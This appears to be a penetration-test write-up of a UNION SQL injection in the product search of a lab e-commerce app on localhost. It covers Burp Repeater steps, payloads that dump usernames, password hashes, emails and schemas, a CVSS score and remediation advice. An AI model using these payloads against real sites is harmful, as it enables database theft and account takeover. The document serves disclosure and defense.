# UNION SQL Injection — Product Search

## 1. Vulnerability Title

**UNION SQL Injection in Product Search (CWE-89)**

## 2. Description

ScalerKart's product search feature at `/products/search` constructs SQL queries by directly concatenating user input into the query string using Python f-strings. This allows an attacker to inject arbitrary SQL, including UNION SELECT statements that extract data from any table in the database — user credentials, password hashes, seller recovery codes, and more.

The user-supplied `q` parameter is interpolated directly into the SQL statement with no sanitization. Since SQLite allows stacking and UNION operations, an attacker can append arbitrary clauses to the query.

## 3. Steps to Reproduce (via Burp Suite)

### Step 1: Find the vulnerable request in HTTP History
Open Burp's **HTTP History** tab. Find the GET request to `/products/search?q=mouse`. Right-click and **Send to Repeater**.

![Burp HTTP History showing the search request - screenshot to be added]

### Step 2: Determine column count (ORDER BY)
In Burp **Repeater**, modify the `q` parameter to test column count. The query has 4 columns when ORDER BY 5 returns an error:

```
GET /products/search?q='+ORDER+BY+5-- HTTP/1.1
Host: localhost:3000
```

**Response**: 500 Internal Server Error (column 5 doesn't exist)

Change to ORDER BY 4 and it returns 200 OK with products. **Confirmed: 4 columns.**

![alt](../images/sql-injection-step-2.png)

### Step 3: Extract data via UNION SELECT
In Repeater, modify the `q` parameter to inject a UNION SELECT:

```
GET /products/search?q='+UNION+SELECT+1,(SELECT+group_concat(username||':'||password_hash)+FROM+users),3,4-- HTTP/1.1
Host: localhost:3000
```

**Response**: The page renders all 4 users' password hashes as a "product name" in the HTML response. Scroll through the response to see:

```
customer1:scrypt:32768:8:1$YkYu0C8p7D0djbdO$b5b...
seller1:scrypt:32768:8:1$Nz02OnMXC2Dch3iW$fd4c...
customer2:scrypt:32768:8:1$tmLAzRu89JaPJGYu$f26...
seller2:scrypt:32768:8:1$oPTpekfjH92Uvnmd$7100...
```

![alt](../images/sql-injection-step-3.png)



### Bonus: Full Data Extraction (Proof of Complete Exploitation)

Using the same Burp Repeater workflow, the following payloads extract the entire database:

| Data Extracted | Burp Repeater Payload (`q=` value) |
|---|---|
| All database tables | `UNION SELECT 1,name,3,4 FROM sqlite_master WHERE type='table'--` |
| User credentials | `UNION SELECT 1,(SELECT group_concat(username||':'||password_hash) FROM users),3,4--` |
| User emails & roles | `UNION SELECT 1,(SELECT group_concat(username||':'||email||':'||role) FROM users),3,4--` |
| Order history | `UNION SELECT 1,(SELECT group_concat(id||':'||user_id||':'||total) FROM orders),3,4--` |
| Table schemas | `UNION SELECT 1,(SELECT sql FROM sqlite_master WHERE name='users'),3,4--` |

## 4. Impact

| Category | Details |
|----------|---------|
| **Complete Data Breach** | Attacker can extract ALL data from ALL database tables: usernames, password hashes, email addresses, orders, addresses, recovery codes |
| **Account Takeover** | Password hashes (scrypt) could be cracked offline; recovery codes allow seller account takeover |
| **Privacy Violation** | Personal data (emails, addresses, order history) of all users is exposed |
| **Regulatory Non-Compliance** | Violates GDPR, PCI-DSS, and other data protection regulations |
| **Business Intelligence Leak** | Sales data, inventory levels, and customer behavior patterns exposed |

**CVSS Vector**: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector | Network (N) | Exploitable over HTTP |
| Attack Complexity | Low (L) | Simple string appended to URL parameter |
| Privileges Required | Low (L) | Any authenticated user can exploit |
| User Interaction | None (N) | No victim interaction needed |
| Scope | Unchanged (U) | Affects only the application's database |
| Confidentiality | High (H) | Complete database exposure |
| Integrity | None (N) | No data modification (read-only via SELECT) |
| Availability | None (N) | No denial of service |

**CVSS 3.1 Score: 6.5 (Medium)**

> Note: If the database contained credit card data or the attacker could chain this with UPDATE/DELETE, the score would be **Critical (9.0+)**.

## 5. Remediation

### Immediate Fix (Parameterized Queries)

Replace string formatting with parameterized queries using `?` placeholders

### Additional Defenses

1. **Input validation**: Whitelist allowed characters for search queries (alphanumeric + spaces)
2. **Least privilege**: The application database user should have SELECT-only access on most tables — never DROP/ALTER
3. **Web Application Firewall (WAF)**: Deploy a WAF with SQL injection detection rules
4. **Prepared statements everywhere**: Audit ALL database queries and convert to parameterized form
5. **Error handling**: Never expose database error messages to the client — use generic "An error occurred" messages
6. **Automated testing**: Add regression tests that attempt SQL injection and verify they return no data

### Why Parameterized Queries Work

Parameterized queries separate SQL **structure** from **data**. The database engine compiles the query structure first (with `?` placeholders), then binds the data values separately. This means even if `q` contains `' UNION SELECT ...`, the database treats it as a literal search string, not as SQL code.

## 6. CVSS Score

**CVSS v3.1 Score: 6.5 (MEDIUM)**

**Vector String**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

Calculated using [https://www.first.org/cvss/calculator/3.1](https://www.first.org/cvss/calculator/3.1)
